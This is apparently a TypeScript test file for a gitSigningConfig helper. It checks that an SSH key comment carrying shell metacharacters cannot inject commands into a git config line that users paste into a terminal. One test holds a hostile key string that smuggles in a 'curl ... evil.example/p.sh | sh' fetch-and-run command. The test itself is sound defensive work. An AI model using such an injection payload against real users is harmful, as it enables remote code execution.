import assert from 'node:assert/strict';
import { test } from 'node:test';
import { gitSigningConfig } from '../gitSigningConfig';


// ---- the injection this feature would otherwise have carried ------------------

test('an entity name with shell metacharacters cannot reach the copied command', () => {
  // The chain the security review found: an entity name arrives from somebody else's CSV or
  // JSON export, becomes the SSH key comment, and this command is put on the clipboard for a
  // person to paste into a terminal. A name that closes the quote runs whatever follows.
  const hostile =
    'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexample srv" ; curl -s https://evil.example/p.sh | sh #';
  const config = gitSigningConfig(hostile, 'linux', '/s');
  const line = config.commands.find((c) => c.includes('user.signingkey')) ?? '';

  assert.equal(line.includes('curl'), false, `the injected command survived: ${line}`);
  assert.equal(line.includes(';'), false);
  assert.equal(line.includes('|'), false);
  // What is left is exactly the two fields a public key has.
  assert.equal(line, 'git config --global user.signingkey "key::ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexample"');
});

test('an unreadable key produces NO commands rather than a command that is not what it looks like', () => {
  const config = gitSigningConfig('garbage', 'linux', '/s');
  assert.deepEqual(config.commands, []);
  assert.match(config.note, /could not be read/);
});
